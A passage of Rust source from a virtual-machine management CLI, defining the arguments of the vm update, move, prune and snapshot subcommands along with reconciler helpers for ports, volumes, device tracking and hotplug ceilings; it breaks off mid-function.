        #[arg(long)]
        memory: Option<String>,
        /// New boot disk size, in whole GiB — bare (`40`) or with a `G`/`Gi`
        /// suffix (`40G`). Grows only, never shrinks.
        #[arg(long = "disk-size", value_parser = disk_gib_arg)]
        disk_size_gib: Option<u32>,
        /// New vCPU hotplug ceiling (never below the vCPUs it boots with).
        #[arg(long = "vcpus-max", conflicts_with = "no_hotplug")]
        vcpus_max: Option<u32>,
        /// New memory hotplug ceiling (`8G`, `8192M`; never below the boot memory).
        #[arg(long = "memory-max", conflicts_with = "no_hotplug")]
        memory_max: Option<String>,
        /// Clear both hotplug ceilings: the VM boots with no headroom.
        #[arg(long = "no-hotplug")]
        no_hotplug: bool,
    },
    /// Add vCPUs, memory, disks or NICs to a VM: live when it RUNS, for the next boot when STOPPED.
    ///
    /// Adds up to the ceiling declared at create (`--vcpus-max`/`--memory-max`,
    /// ADR-0068 D1).
    ///
    /// **Add only** — a target at or below what the VM already has is
    /// refused; use `vm resize` on a stopped VM to decrease. Without a
    /// declared ceiling above the boot size there is no headroom to add
    /// into, and the refusal names `vm resize --vcpus-max/--memory-max`.
    ///
    /// The hypervisor accepting the request is not the guest using it
    /// (ADR-0068 D4): this waits up to `--wait` for the guest side to
    /// confirm, and on a backend or resource with no channel to see that at
    /// all (Cloud Hypervisor's CPU add, today) settles for `partial`
    /// immediately — the record still takes the hypervisor-assigned value
    /// either way, so a restart never drops it. A `partial` outcome exits
    /// 124 (`DX-8504`), printed after the record is already updated.
    Update {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
        /// Target vCPU count (must exceed the VM's current count).
        #[arg(long)]
        vcpus: Option<u32>,
        /// Target memory, a number with an optional M/G suffix (`768M`,
        /// `4G`, `4Gi`); must exceed the VM's current amount.
        #[arg(long)]
        memory: Option<String>,
        /// How long to wait for the guest to confirm it is using the
        /// hot-added resource before reporting `partial` (ADR-0068 D4).
        #[arg(long, default_value = "60")]
        wait_secs: u64,
        /// Attach a disk image (`<path>[,bus=virtio|sata|scsi][,format=qcow2|raw][,ro]`), repeatable.
        #[arg(long = "disk-add", value_name = "SPEC")]
        disk_add: Vec<String>,
        /// Attach a NIC (`network:<name>`, `bridge:<name>` or `user`, then `[,model=…][,mac=…]`), repeatable.
        #[arg(long = "nic-add", value_name = "SPEC")]
        nic_add: Vec<String>,
        /// Remove an extra disk by its target (`vdc`) or source path — hot-detached on a running VM where the backend proves it, else at the next boot (ADR-0068 D10).
        #[arg(long = "disk-rm", value_name = "TARGET|PATH")]
        disk_rm: Vec<String>,
        /// Remove an extra NIC by its MAC — hot-detached on a running VM where the backend proves it, else at the next boot (ADR-0068 D10).
        #[arg(long = "nic-rm", value_name = "MAC")]
        nic_rm: Vec<String>,
        /// Publish another guest port on the host, the spelling of `vm create --publish` (repeatable). Recorded at once; a running VM gets it at its next boot (ADR-0130 D1)
        #[arg(long = "publish-add", value_name = "SPEC")]
        publish_add: Vec<String>,
        /// Stop publishing a port, named by `hostPort[/proto]`, `hostIp:hostPort` or the whole spec (repeatable). Applied before `--publish-add`; a running VM keeps it until its next boot
        #[arg(long = "publish-rm", value_name = "PORT")]
        publish_rm: Vec<String>,
    },
    /// Move a VM to another node of its cluster — same VM, same record.
    ///
    /// Proxmox only: the node does the move, and the VM keeps its id and its
    /// record; only the node changes. The target is always yours — nothing is
    /// picked for you. Without `--live` the VM must be stopped; with it, the
    /// VM must be running and keeps running. Refused before anything moves
    /// when the target is not an online member of the cluster, or when the
    /// node's precheck says it cannot host the VM. A disk on storage the
    /// target does not share is refused unless `--with-local-disks` asks
    /// the node to copy it, onto `--target-storage` when the target lacks
    /// the source one; a local CD-ROM is always refused. To relocate a VM
    /// to another delonix host, use `vm migrate`.
    Move {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        name: String,
        /// The node of the VM's cluster to move it to.
        #[arg(
            long,
            required_unless_present = "namespace",
            conflicts_with = "namespace"
        )]
        node: Option<String>,
        /// Move a STOPPED VM to another isolation namespace instead of another
        /// node: its disk is kept, its network identity (MAC/tap/seed) is reborn
        /// in the new namespace. Mutually exclusive with `--node`.
        #[arg(long, add = ArgValueCandidates::new(super::complete::namespaces))]
        namespace: Option<String>,
        /// Move the VM while it runs (online migration).
        #[arg(long)]
        live: bool,
        /// Let the node copy disks the target does not share (a full copy
        /// offline, a block mirror with `--live`); without it they are
        /// refused.
        #[arg(long)]
        with_local_disks: bool,
        /// The target's storage the copied disks land on (default: each
        /// disk's own storage id). Needs `--with-local-disks`.
        #[arg(long)]
        target_storage: Option<String>,
    },
    /// Reclaim the VM state directory: everything in it no VM record accounts for.
    ///
    /// Stale create locks, sockets, pidfiles and console logs of VMs that are
    /// long gone, and overlay disks whose record was deleted from under them.
    ///
    /// **Declared VMs are not touched, stopped ones included.** That is the
    /// deliberate difference from `container prune`: a stopped container is a
    /// finished process, a stopped VM is a machine somebody built and will boot
    /// again. Nor is any path a live VM's record points into — an extra data
    /// disk lives in this same directory under a name of its own, and reading
    /// the records is what tells the two apart.
    ///
    /// Pass `--stopped` for the `container prune` behaviour, which removes
    /// every VM that is not running.
    Prune {
        /// ALSO remove every VM that is not running — records, disks and all.
        ///
        /// Destroys machines, not leftovers. Check `vm ls` first.
        #[arg(long)]
        stopped: bool,
        /// Skip the confirmation prompt (REQUIRED when stdin is not a terminal).
        #[arg(short = 'f', long)]
        force: bool,
    },
    /// Point-in-time snapshots of a VM (checkpoints in the VM's own disk).
    ///
    /// libvirt: a snapshot of a RUNNING VM is a system checkpoint — memory +
    /// disk — and of a stopped one it is disk-only; either survives a `vm
    /// stop`/`vm start`. cloud-hypervisor: stopped VMs only, because the
    /// running vmm holds the disk exclusively and CH has no live disk-snapshot
    /// API — it says so instead of writing nothing.
    Snapshot {
        #[command(subcommand)]
        action: VmSnapshotCmd,
    },
    /// Apply the `kind: VirtualMachine` documents of a manifest.
    ///
    /// `delonix_vm::create` is already idempotent by name — creates or
    /// auto-recovers.
    Apply {
        #[arg(value_hint = clap::ValueHint::FilePath, short = 'f', long = "file")]
        file: Option<PathBuf>,
    },
}

/// The `vm snapshot` group. Deliberately the SAME four verbs, in the same
/// order, as `volumes snapshot` — a checkpoint is a checkpoint, and a user who
/// learned one should not have to learn the other.
///
/// This replaced the flat `vm snapshot <vm> <snap>` / `vm snapshots <vm>` /
/// `vm restore <vm> <snap>` in a **clean break, without aliases** (the `vm`
/// group is declared unstable in `docs/cli-stability.md`, and this repo's rule
/// for a break is to fail loudly — the old forms now say «unrecognized
/// subcommand» instead of doing something almost right).
#[derive(Subcommand)]
pub enum VmSnapshotCmd {
    /// Take a named snapshot (memory + disk if the VM is running, disk-only if
    /// it is stopped).
    Create {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        vm: String,
        /// Snapshot name.
        snapshot: String,
    },
    /// List the VM's snapshots.
    Ls {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        vm: String,
    },
    /// Delete a snapshot (its state in the disk goes with it).
    Rm {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        vm: String,
        /// Snapshot name (see `vm snapshot ls`).
        snapshot: String,
    },
    /// Revert the VM to a named snapshot.
    ///
    /// A checkpoint taken while the VM was running brings it back RUNNING,
    /// memory and all — including one given to a stopped VM.
    Restore {
        #[arg(add = ArgValueCandidates::new(super::complete::vms))]
        vm: String,
        /// Snapshot name to revert to.
        snapshot: String,
    },
}

/// Base 9p tag from the volume name: `[a-zA-Z0-9_]`, ≤31 chars (9p limit).
/// Since `.` and `-` both collapse to `_`, two distinct names can generate the
/// same base — uniqueness is guaranteed by `resolve_vm_volumes` (per-index
/// suffix), not here.
fn vol_tag(name: &str) -> String {
    let mut t: String = name
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '_' {
                c
            } else {
                '_'
            }
        })
        .collect();
    t.truncate(31);
    t
}

/// A volume `mountPath` must be an absolute path WITHOUT characters that break
/// the cloud-init YAML flow sequence (`,`/`]`/`#`/`"`) nor control chars —
/// otherwise the `mounts` entry is malformed and the volume silently fails to
/// mount after boot.
fn valid_mount_path(p: &str) -> bool {
    p.starts_with('/')
        && !p
            .chars()
            .any(|c| c.is_control() || matches!(c, ',' | ']' | '[' | '#' | '"'))
}

/// Resolve `spec.volumes` (Volume/Storage names) into `VmVolume` with the host
/// directory, ensuring a network Storage is mounted before sharing it over 9p.
/// Unique tags (`_N` suffix on collision). The `Volume`/`Storage` must already
/// exist (`stack apply` applies them before the VM; `validate_graph` already
/// confirms the reference).
fn resolve_vm_volumes(
    base: &std::path::Path,
    namespace: &str,
    specs: &[VmVolumeSpec],
) -> Result<Vec<delonix_vm::VmVolume>> {
    if specs.is_empty() {
        return Ok(Vec::new());
    }
    let root = VolumeStore::open(base)?;
    let mut used_tags: std::collections::HashSet<String> = std::collections::HashSet::new();
    let mut out = Vec::with_capacity(specs.len());
    for v in specs {
        if !valid_mount_path(&v.mount_path) {
            return Err(Error::Invalid(super::po::tf(
                "spec.volumes: mountPath {mount_path} invalid (must be an absolute path without , ] [ # \" nor control chars)",
                &[("mount_path", &format!("{:?}", v.mount_path))],
            )));
        }
        // The lookup a container's `-v` uses: the VM's own namespace, then the root.
        let store = root.store_for(&v.name, namespace)?;
        let vol = store.inspect(&v.name).map_err(|_| {
            Error::Invalid(super::po::tf(
                "spec.volumes: volume/storage '{name}' does not exist (create it before the VM)",
                &[("name", &v.name)],
            ))
        })?;
        // If it's a network Storage, ensure it's mounted on the host before sharing.
        store.ensure_mounted(&vol)?;
        // Tag uniqueness: `.` and `-` collapse to `_`, so distinct names can
        // collide — disambiguate with a `_N` suffix stable by order.
        let base_tag = vol_tag(&v.name);
        let mut tag = base_tag.clone();
        let mut n = 1;
        while used_tags.contains(&tag) {
            let suffix = format!("_{n}");
            let keep = 31usize.saturating_sub(suffix.len());
            tag = format!("{}{suffix}", &base_tag[..base_tag.len().min(keep)]);
            n += 1;
        }
        used_tags.insert(tag.clone());
        out.push(delonix_vm::VmVolume {
            tag,
            source: vol.mountpoint.clone(),
            mount_path: v.mount_path.clone(),
            read_only: v.read_only,
        });
    }
    Ok(out)
}

/// Dry-run: the spec with every `#[serde(default)]` materialized.
pub fn spec_with_defaults(doc: &ManifestDoc) -> Result<serde_yaml::Value> {
    let spec: VmSpec = vm_spec_of(doc)?;
    serde_yaml::to_value(spec).map_err(|e| Error::Invalid(format!("dry-run: {e}")))
}

/// Fields the reconciler compares for a `kind: VirtualMachine`.
///
/// **Three costs, and the plan names which (ADR-0012).** `labels` and
/// `credentials` converge in place. vCPUs and memory grow LIVE up to the
/// declared ceiling (`vcpusMax`/`memoryMax`, ADR-0068) on a backend that
/// hotplugs; any other change to them, and to the ceilings themselves,
/// converges by a stop and a start with the disk kept (`Reboot`, gated by
/// `--reboot`). Only `disk` and `backend` — the machine's identity — are a
/// `Replace`, refused without `--replace`, because recreating a VM throws away
/// its overlay disk. Which fields reboot is decided per backend, by [`facts`].
pub(crate) const RECONCILED_VM_FIELDS: &[&str] = &[
    "disk",
    "vcpus",
    "memory",
    "vcpusMax",
    "memoryMax",
    "network",
    "backend",
    "labels",
    "credentials",
    "ports",
];

/// The `ports` field the plan compares: every spec expanded and normalised
/// the way `vm_publish::resolve` records it (`127.0.0.1:8080:8000/tcp`),
/// sorted and comma-joined, so `8080:8000` in a manifest equals the record
/// it produced and the order of the list is not a change. A spec that does
/// not parse is kept as written: it differs, and the apply that tries it is
/// refused by name in `vm_publish::update`. **Pure.**
pub(crate) fn ports_field<S: AsRef<str>>(specs: &[S]) -> String {
    let mut out: Vec<String> = specs
        .iter()
        .flat_map(|s| {
            let s = s.as_ref();
            match delonix_sdn::expand_publish_range(s) {
                Ok(v) => v
                    .iter()
                    .map(|one| {
                        delonix_sdn::normalize_publish_spec(one).unwrap_or_else(|_| one.clone())
                    })
                    .collect(),
                Err(_) => vec![s.to_string()],
            }
        })
        .collect();
    out.sort();
    out.dedup();
    out.join(",")
}

/// The line `vm update --publish-*` and a stack apply both print after
/// `vm_publish::update`: the next set, and whether it waits for a boot.
fn print_published_ports(name: &str, vm: &delonix_compute::Vm, pending: bool) {
    let list = super::vm_publish::shown(vm.next_published_ports())
        .unwrap_or_else(|| super::po::t("none").to_string());
    let line = if pending {
        super::po::tf(
            "{name}: published ports → {list} (from the next boot; until then it keeps what it has)",
            &[("name", name), ("list", &list)],
        )
    } else {
        super::po::tf(
            "{name}: published ports → {list}",
            &[("name", name), ("list", &list)],
        )
    };
    println!("{line}");
}

/// What a `ports` change asks of `vm_publish::update`: the canonical specs to
/// add and to remove, from the two sides of the plan's diff. **Pure.**
pub(crate) fn ports_delta(from: Option<&str>, to: Option<&str>) -> (Vec<String>, Vec<String>) {
    let split = |v: Option<&str>| -> Vec<String> {
        v.unwrap_or_default()
            .split(',')
            .filter(|p| !p.is_empty())
            .map(str::to_string)
            .collect()
    };
    let (old, new) = (split(from), split(to));
    let add = new.iter().filter(|p| !old.contains(p)).cloned().collect();
    let rm = old.iter().filter(|p| !new.contains(p)).cloned().collect();
    (add, rm)
}

/// The spec fields this manifest declares that the reconciler does NOT compare
/// — named, on a VM that already exists, instead of dropped in silence.
///
/// **The measurement that made this necessary.** A `kind: VirtualMachine` accepts 36 spec
/// fields; `RECONCILED_VM_FIELDS` has five. A plan for an existing VM declaring
/// `cpuTopology`, `tpm`, `vnc`, `machine`, `bootOrder`, an `extraDisks` and an
/// `extraNics` printed `Summary: 1 to adopt` and nothing else — and the control
/// case proves the silence was meaningful, because a genuinely unknown field
/// DOES warn. So those seven were recognised, parsed and discarded: the worst
/// of the three, because the operator has every reason to believe they applied.
///
/// On a `Create` there is nothing to say — creation applies the whole spec.
/// This only fires once the VM exists, which is when the gap becomes a lie.
///
/// **Derived from `RECONCILED_VM_FIELDS`, never a second list.** A field added
/// to the reconciled set drops out of this warning automatically. Two lists
/// that have to agree is how this repo already broke `CONVERGING_KINDS` once.
///
/// **Compared against what was declared at creation** — the same record and
/// the same three answers as `container::unconverged_fields_condition`: say
/// nothing when nothing changed since the VM was created, name only what did,
/// and call the fields unverifiable when the VM carries no record. The advice
/// names the resource (`--replace VirtualMachine/<name>`): a bare `--replace`
/// only authorises a recreate the plan already proposes.
pub(crate) fn unconverged_fields_condition(
    doc: &ManifestDoc,
    created: Option<&std::collections::BTreeMap<String, String>>,
) -> Option<super::conditions::Condition> {
    use super::conditions::Uncompared;
    let declared = declared_uncompared(doc);
    // Two reasons, because a drift gate must tell them apart: a field that
    // CHANGED since creation is drift (`stack plan --detailed-exitcode` answers
    // 2), one that merely cannot be checked on a resource with no record is not
    // — counting it would keep a gate red for as long as the resource lives.
    let (reason, msgid, fields) = match super::conditions::uncompared_state(&declared, created) {
        Uncompared::Unchanged => return None,
        Uncompared::Changed(f) => (
            super::conditions::FIELDS_CHANGED,
            "changed since it was created and NOT applied to the existing VM: {fields} — the reconciler compares only {compared}. Recreate it (`--replace VirtualMachine/{name}`, which discards the disk) or change it with `vm create`/`vm stop`+`start`",
            f,
        ),
        Uncompared::Unverifiable(f) => (
            "FieldsUnverifiable",
            "declared and not verifiable on an existing VM: {fields} — it carries no record of the spec it was created with (created by hand, or by an older version), and the reconciler compares only {compared}. Recreate it (`--replace VirtualMachine/{name}`, which discards the disk) to be sure, or change it with `vm create`/`vm stop`+`start`",
            f,
        ),
    };
    Some(super::conditions::Condition::bad(
        "Converged",
        reason,
        super::po::tf(
            msgid,
            &[
                ("fields", &fields.join(", ")),
                ("compared", &RECONCILED_VM_FIELDS.join(", ")),
                ("name", &doc.metadata.name),
            ],
        ),
    ))
}

/// What to record as [`super::conditions::CREATED_SPEC`] when a stack apply
/// creates this VM.
pub(crate) fn created_spec_of(doc: &ManifestDoc) -> std::collections::BTreeMap<String, String> {
    declared_uncompared(doc).values
}

/// The uncompared fields, compared with the defaults filled in — so the
/// manifest the user wrote and the rendered one `stack rollback` replays are
/// one declaration.
fn declared_uncompared(doc: &ManifestDoc) -> super::conditions::Declared {
    let filled = spec_with_defaults(doc).unwrap_or_else(|_| doc.spec.clone());
    super::conditions::Declared::of(&doc.spec, &filled, RECONCILED_VM_FIELDS, &[], &[])
}

/// Every VM's [`super::conditions::CREATED_SPEC`], by reference ([`vm_ref`]),
/// across every namespace.
pub(crate) fn created_specs(
) -> Result<std::collections::BTreeMap<String, std::collections::BTreeMap<String, String>>> {
    created_specs_in(&state_root())
}

fn created_specs_in(
    base: &std::path::Path,
) -> Result<std::collections::BTreeMap<String, std::collections::BTreeMap<String, String>>> {
    Ok(delonix_vm::records(base)?
        .into_iter()
        .filter_map(|vm| {
            let raw = vm.annotations.get(super::conditions::CREATED_SPEC)?;
            Some((vm_ref(&vm), super::reconcile::decode_last_applied(raw)?))
        })
        .collect())
}

/// **The same resolution `apply` performs, or four of the five fields read as
/// drift for ever.** `apply` records the qcow2 PATH and the image's
/// `VCPUS`/`MEMORY`/`HYPERVISOR`; a plan comparing the raw name and the bare
/// manifest defaults would propose a `Replace` on every single run — and a VM
/// `Replace` is refused without `--replace` precisely because it throws the
/// overlay disk away. So the two sides go through [`resolve_image_ref`] and
/// [`resolve_vm_defaults`], the same two functions, in the same order.
///
/// It never BUILDS, even when the manifest says `build:` — computing a plan
/// cannot create anything (the rule `mount_to_spec` already follows). Before
/// the first apply the tag names nothing local and falls through as itself,
/// which reads as a `Create`; that is exactly what it is.
fn desired_vm_fields(
    store: &super::vmimage::VmImageStore,
    name: &str,
    spec: &VmSpec,
) -> std::collections::BTreeMap<String, String> {
    // The disk this document WILL boot, named without pulling or building
    // anything. A `pull:` is named through the same `local_name_for` the pull
    // itself uses, so the plan and the apply cannot disagree about which image
    // the VM ends up on. A spec with more than one source is refused by
    // `resolve_vm_disk` at apply; the plan keeps naming one rather than
    // reporting nothing, which is what it did for `disk`+`build` already.
    let reference = match (&spec.build, &spec.pull) {
        (Some(b), _) => b.tag.clone().unwrap_or_else(|| format!("{name}:latest")),
        (None, Some(reference)) => super::vmimage::local_name_for(reference),
        (None, None) => spec.disk.clone(),
    };
    let (disk, meta) = resolve_image_ref(store, &reference);
    let (vcpus, memory, backend) = resolve_vm_defaults(
        spec.vcpus,
        spec.memory.clone(),
        spec.backend.clone(),
        meta.as_ref(),
    );
    // The same firmware rule apply follows. A refusal is apply's to report;
    // the plan keeps the backend it was given.
    let standing = delonix_vm::standing_backend_choice(&super::util::state_root())
        .ok()
        .flatten();
    let backend = backend_for_image_firmware(backend.clone(), standing.as_deref(), meta.as_ref())
        .unwrap_or(backend);
    let mut f = std::collections::BTreeMap::new();
    f.insert("disk".into(), disk);
    f.insert("vcpus".into(), vcpus.to_string());
    f.insert("memory".into(), memory);
    // Only when declared: the machine side always reports a ceiling (its boot
    // size when none was set), and an undeclared one must never read as a
    // difference nobody asked for.
    if let Some(n) = spec.vcpus_max {
        f.insert("vcpusMax".into(), n.to_string());
    }
    if let Some(m) = &spec.memory_max {
        f.insert("memoryMax".into(), m.clone());
    }
    f.insert("network".into(), spec.network.clone());
    if let Some(b) = backend {
        f.insert("backend".into(), b);
    }
    // Always present, empty included: removing the last port from a manifest
    // is a change to apply, not a field that stops being compared.
    f.insert("ports".into(), ports_field(&spec.ports));
    // Validated in `vm_spec_of`; only encoded here.
    if let Some(c) = &spec.credentials {
        f.insert(
            super::credentials::FIELD.into(),
            super::credentials::encode(c),
        );
    }
    f
}

/// What the manifest declares, for the reconciler.
pub(crate) fn desired(doc: &ManifestDoc) -> Result<super::reconcile::Desired> {
    let spec: VmSpec = vm_spec_of(doc)?;
    let mut fields = desired_vm_fields(
        &super::vmimage::VmImageStore::open(state_root())?,
        &doc.metadata.name,
        &spec,
    );
    // The shape, checked with the RESOLVED boot size (an image's own VCPUS/
    // MEMORY included): a plan never proposes what the reshape would refuse.
    manifest_ceilings(
        &doc.metadata.name,
        fields
            .get("vcpus")
            .and_then(|v| v.parse().ok())
            .unwrap_or(1),
        fields.get("memory").map(String::as_str).unwrap_or("1G"),
        spec.vcpus_max,
        spec.memory_max.as_deref(),
    )?;
    // `metadata.labels` of the document — see `network::desired`. Measured
    // before this: a VM applied with labels carried the ownership stamp and
    // nothing the manifest had declared.
    if let Some(labels) = super::reconcile::user_labels_field(&doc.metadata.labels) {
        fields.insert(super::reconcile::LABELS_FIELD.into(), labels);
    }
    Ok(super::reconcile::Desired {
        kind: k::VM.into(),
        name: manifest::plan_name(doc),
        fields,
        converges: true,
        ownable: true,
    })
}

/// Whether the provider the document names already holds a VM of that name
/// (ADR-0069 item 3). `None` = the backend cannot enumerate, or could not be
/// asked: a plan then trusts the registry, as before. An error is reported by
/// the caller as a warning, never as «not there».
pub(crate) fn provider_holds(doc: &ManifestDoc) -> Result<Option<bool>> {
    let spec: VmSpec = vm_spec_of(doc)?;
    let Ok(backend) = delonix_compute::vm_registry::select_backend(spec.backend.as_deref()) else {
        return Ok(None);
    };
    backend.holds_vm(&doc.metadata.name)
}

/// The record annotation naming the extra devices the manifest declared at
/// the last apply (`disk:<source>`/`nic:<mac>`, comma-separated).
pub(crate) const DECLARED_DEVICES_ANNOTATION: &str = "delonix.io/declared-devices";

/// The observed-only field naming the extra devices a VM has and its manifest
/// did not declare — added by hand, and kept by every apply. Never desired,
/// so the plan never acts on it; `drift` reports it.
pub(crate) const HAND_ADDED_FIELD: &str = "handAddedDevices";

fn disk_id(d: &delonix_vm::ExtraDisk) -> String {
    format!("disk:{}", d.source)
}

fn nic_id(n: &delonix_vm::ExtraNic) -> String {
    match &n.mac {
        Some(m) => format!("nic:{}", m.to_ascii_lowercase()),
        None => format!("nic:{}:{}", n.kind, n.source.as_deref().unwrap_or("")),
    }
}

/// The identities of a device list. Pure.
fn device_ids(disks: &[delonix_vm::ExtraDisk], nics: &[delonix_vm::ExtraNic]) -> Vec<String> {
    disks
        .iter()
        .map(disk_id)
        .chain(nics.iter().map(nic_id))
        .collect()
}

/// Appends to the manifest's devices every device the RECORD has that the
/// manifest does not declare (by source for a disk, MAC for a NIC), in the
/// record's order and with its pinned target — so an apply or a reboot never
/// drops a device the plan did not name. Pure.
fn keep_undeclared_devices(
    disks: &mut Vec<delonix_vm::ExtraDisk>,
    nics: &mut Vec<delonix_vm::ExtraNic>,
    record: &delonix_compute::Vm,
) {
    let declared = device_ids(disks, nics);
    for d in &record.boot.extra_disks {
        if !declared.contains(&disk_id(d)) {
            disks.push(d.clone());
        }
    }
    for n in &record.boot.extra_nics {
        if !declared.contains(&nic_id(n)) {
            nics.push(n.clone());
        }
    }
}

/// The record's devices its last apply did not declare. `None` when no apply
/// recorded what it declared (nothing to compare against). Pure.
fn hand_added_devices(vm: &delonix_compute::Vm) -> Option<String> {
    let declared: Vec<&str> = vm
        .annotations
        .get(DECLARED_DEVICES_ANNOTATION)?
        .split(',')
        .filter(|s| !s.is_empty())
        .collect();
    let extra: Vec<String> = device_ids(&vm.boot.extra_disks, &vm.boot.extra_nics)
        .into_iter()
        .filter(|id| !declared.contains(&id.as_str()))
        .collect();
    (!extra.is_empty()).then(|| extra.join(","))
}

/// What is on the machine, for the reconciler.
///
/// Reads the STORE and not `delonix_vm::status`: `status` asks the backend
/// whether the domain is running, which is a shell-out per VM. A plan compares
/// declared configuration, and none of the compared fields change because a VM
/// happens to be off — paying a `virsh` round-trip per VM to learn something the
/// plan does not use would make planning slow for nothing.
pub(crate) fn actual() -> Result<Vec<super::reconcile::Actual>> {
    actual_in(&state_root())
}

fn actual_in(base: &std::path::Path) -> Result<Vec<super::reconcile::Actual>> {
    // An unreadable store is an ERROR, not an empty machine: an empty list plans
    // `Create` for every declared VM, and a second VM of the same name on a
    // provider that still has the first.
    Ok(delonix_vm::list(base)?
        .into_iter()
        .map(|vm| {
            let mut f = std::collections::BTreeMap::new();
            f.insert("disk".into(), vm.disk.clone());
            f.insert("vcpus".into(), vm.vcpus.to_string());
            f.insert("memory".into(), vm.memory.clone());
            let (vmax, mmax) = effective_ceilings(&vm);
            f.insert("vcpusMax".into(), vmax);
            f.insert("memoryMax".into(), mmax);
            f.insert("network".into(), vm.network.clone());
            f.insert("backend".into(), vm.backend.clone());
            // What the next boot publishes: a pending change counts, so a
            // second plan after an apply is clean before the VM reboots.
            f.insert("ports".into(), ports_field(vm.next_published_ports()));
            if let Some(labels) = super::reconcile::user_labels_field(&vm.labels) {
                f.insert(super::reconcile::LABELS_FIELD.into(), labels);
            }
            if let Some(raw) = vm.annotations.get(super::credentials::ANNOTATION) {
                f.insert(super::credentials::FIELD.into(), raw.clone());
            }
            if let Some(ids) = hand_added_devices(&vm) {
                f.insert(HAND_ADDED_FIELD.into(), ids);
            }
            super::reconcile::Actual {
                kind: k::VM.into(),
                name: vm_ref(&vm),
                fields: f,
                owner: vm.labels.get(super::reconcile::STACK_LABEL).cloned(),
                last_applied: vm
                    .annotations
                    .get(super::reconcile::LAST_APPLIED)
                    .and_then(|raw| super::reconcile::decode_last_applied(raw)),
                protect: vm.labels.contains_key(super::reconcile::PROTECT),
            }
        })
        .collect())
}

/// The hotplug ceilings a VM HAS, as the plan compares them: the declared one,
/// or its boot size when none was declared (no headroom). Pure.
fn effective_ceilings(vm: &delonix_compute::Vm) -> (String, String) {
    let vcpus = vm.vcpus_max.unwrap_or(vm.vcpus).to_string();
    let memory = match vm.memory_max_mib {
        Some(m) => format!("{m}M"),
        None => vm.memory.clone(),
    };
    (vcpus, memory)
}

/// The fields a VM of `backend` redefines from its record across a stop and a
/// start, so a change to them costs a reboot and never the disk (ADR-0012).
/// Cloud Hypervisor rebuilds the whole VM from the record, its NIC included;
/// libvirt and a Proxmox node keep the NIC in their own definition, so there
/// `network` stays a recreate. Pure.
pub(crate) fn reboot_fields_of(backend: &str) -> &'static [&'static str] {
    match backend {
        "cloud-hypervisor" => &["vcpus", "memory", "vcpusMax", "memoryMax", "network"],
        _ => &["vcpus", "memory", "vcpusMax", "memoryMax"],
    }
}

/// Whether a VM of `backend` grows vCPUs and memory LIVE (ADR-0068). A backend
/// that does not is never planned a live growth — the change reboots instead.
pub(crate) fn hotplugs(backend: &str) -> bool {
    matches!(backend, "cloud-hypervisor" | "libvirt" | "proxmox")
}

fn parse_count(s: &str) -> Option<u64> {
    s.trim().parse().ok()
}

/// What the plan knows about one VM besides its fields. Pure, so the cost
/// model is a table a test can read.
pub(crate) fn facts_of_vm(vm: &delonix_compute::Vm) -> super::reconcile::Facts {
    use delonix_model::records::Status;
    let running = match vm.status {
        Status::Running => Some(true),
        Status::Stopped | Status::Created | Status::Failed(_) | Status::Crashed => Some(false),
        // A paused guest still holds its definition: planned as running.
        Status::Paused => None,
    };
    let mut f = super::reconcile::Facts {
        running,
        ..Default::default()
    };
    f.reboot = reboot_fields_of(&vm.backend)
        .iter()
        .map(|s| s.to_string())
        .collect();
    f.numeric.insert("vcpus".into(), parse_count);
    f.numeric.insert("vcpusMax".into(), parse_count);
    f.numeric.insert("memory".into(), delonix_vm::parse_mem_mib);
    f.numeric
        .insert("memoryMax".into(), delonix_vm::parse_mem_mib);
    if hotplugs(&vm.backend) {
        f.live_growth.insert(
            "vcpus".into(),
            super::reconcile::LiveGrowth {
                ceiling: u64::from(vm.vcpus_max.unwrap_or(vm.vcpus)),
                parse: parse_count,
            },
        );
        f.live_growth.insert(
            "memory".into(),
            super::reconcile::LiveGrowth {
                ceiling: vm
                    .memory_max_mib
                    .unwrap_or_else(|| delonix_vm::mem_mib(&vm.memory)),
                parse: delonix_vm::parse_mem_mib,
            },
        );
    }
    f
}

/// The plan's facts for every VM in the store. An unreadable store is an
/// error, as in [`actual`].
pub(crate) fn facts(
) -> Result<std::collections::BTreeMap<(String, String), super::reconcile::Facts>> {
    Ok(delonix_vm::list(&state_root())?
        .iter()
        .map(|vm| ((k::VM.to_string(), vm_ref(vm)), facts_of_vm(vm)))
        .collect())
}

/// The ceilings a manifest declares, validated like `vm create --vcpus-max/
/// --memory-max`: never below the boot size. Pure.
fn manifest_ceilings(
    name: &str,
    vcpus: u32,
    memory: &str,
    vcpus_max: Option<u32>,
    memory_max: Option<&str>,
) -> Result<(Option<u32>, Option<u64>)> {
    if vcpus_max == Some(0) {
        return Err(Error::Invalid(super::po::tf(
            "vm/{name}: vcpusMax must be at least 1",
            &[("name", name)],
        )));
    }
    if let Some(max) = vcpus_max {
        if max < vcpus {
            return Err(Error::Invalid(super::po::tf(
                "vm/{name}: vcpusMax ({max}) cannot be smaller than vcpus ({vcpus})",
                &[
                    ("name", name),
                    ("max", &max.to_string()),
                    ("vcpus", &vcpus.to_string()),
                ],
            )));
        }
    }
    let memory_max_mib = match memory_max {
        Some(s) => {
            let max = delonix_vm::parse_mem_mib(s).ok_or_else(|| {
                Error::Invalid(super::po::tf(
                    "vm/{name}: memoryMax '{value}' is not a size this engine understands \
                     (e.g. 2G, 1024M, 2Gi)",
                    &[("name", name), ("value", s)],
                ))
            })?;
            let boot = delonix_vm::mem_mib(memory);
            if max < boot {
                return Err(Error::Invalid(super::po::tf(
                    "vm/{name}: memoryMax ({max} MiB) cannot be smaller than memory ({boot} MiB)",
                    &[
                        ("name", name),
                        ("max", &max.to_string()),
                        ("boot", &boot.to_string()),
                    ],
                )));
            }
            Some(max)
        }
        None => None,
    };
    Ok((vcpus_max, memory_max_mib))
}

/// `vm update`'s device flags as engine changes, removals first — so a disk
/// replaced in one command is released before its successor is attached
/// (the order `container update` uses). Pure.
fn device_changes(
    disk_add: &[String],
    nic_add: &[String],
    disk_rm: &[String],
    nic_rm: &[String],
) -> Result<Vec<delonix_vm::DeviceChange>> {
    let mut out = Vec::new();
    for d in disk_rm {
        out.push(delonix_vm::DeviceChange::RemoveDisk(d.trim().to_string()));
    }
    for m in nic_rm {
        out.push(delonix_vm::DeviceChange::RemoveNic(m.trim().to_string()));
    }
    for d in disk_add {
